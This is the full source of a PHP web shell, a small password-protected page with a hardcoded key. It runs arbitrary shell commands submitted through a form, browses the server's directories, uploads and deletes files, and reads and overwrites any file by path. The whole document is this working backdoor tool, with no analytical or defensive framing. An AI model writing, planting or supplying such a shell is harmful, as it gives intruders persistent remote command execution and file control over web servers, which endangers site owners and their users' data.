<?php
$K='s3cr3t';
if(($_GET['k']??'')!==$K && ($_POST['k']??'')!==$K){die('no');}
function h($s){return htmlspecialchars((string)$s,ENT_QUOTES);}
$d=$_GET['d']??getcwd(); $d=is_dir($d)?realpath($d):getcwd();
if(!empty($_FILES['f']['name'])){ @move_uploaded_file($_FILES['f']['tmp_name'], rtrim($d,'/').'/'.basename($_FILES['f']['name'])); }
if(isset($_GET['del'])){ @unlink($d.'/'.basename($_GET['del'])); }
if(isset($_POST['save'],$_POST['path'])){ @file_put_contents($_POST['path'],$_POST['data']); }
header('Content-Type: text/html; charset=utf-8');
echo '<title>'.h($d).'</title><style>body{font:13px monospace;background:#111;color:#0f0}a{color:#0ff}pre{white-space:pre-wrap;background:#000;padding:6px}td{padding:1px 8px}</style>';
echo '<b>'.h($d).'</b> &middot; <a href="?k='.$K.'&d='.h(dirname($d)).'">up</a><hr>';
if(isset($_POST['c'])){ echo '<pre>$ '.h($_POST['c'])."\n".h((string)shell_exec($_POST['c'].' 2>&1')).'</pre>'; }
echo '<form method=post><input type=hidden name=k value="'.$K.'"><input name=c size=70 placeholder="cmd"><input type=submit value="run"></form>';
echo '<form method=post enctype=multipart/form-data><input type=hidden name=k value="'.$K.'"><input type=file name=f><input type=submit value="upload"></form><hr><table>';
foreach(scandir($d) as $f){ if($f=='.'||$f=='..')continue; $p=$d.'/'.$f; $q='?k='.$K.'&d='.h($d);
 if(is_dir($p)) echo '<tr><td><a href="'.$q.'&d='.h($p).'">['.h($f).']</a></td><td></td><td></td></tr>';
 else echo '<tr><td><a href="'.$q.'&e='.h($f).'">'.h($f).'</a></td><td>'.filesize($p).'</td><td><a href="'.$q.'&del='.h($f).'">x</a></td></tr>';
}
echo '</table>';
if(isset($_GET['e'])){ $p=$d.'/'.basename($_GET['e']);
 echo '<hr><form method=post><input type=hidden name=k value="'.$K.'"><input type=hidden name=path value="'.h($p).'"><textarea name=data rows=22 cols=110>'.h(@file_get_contents($p)).'</textarea><br><input type=submit name=save value="save"></form>';
}
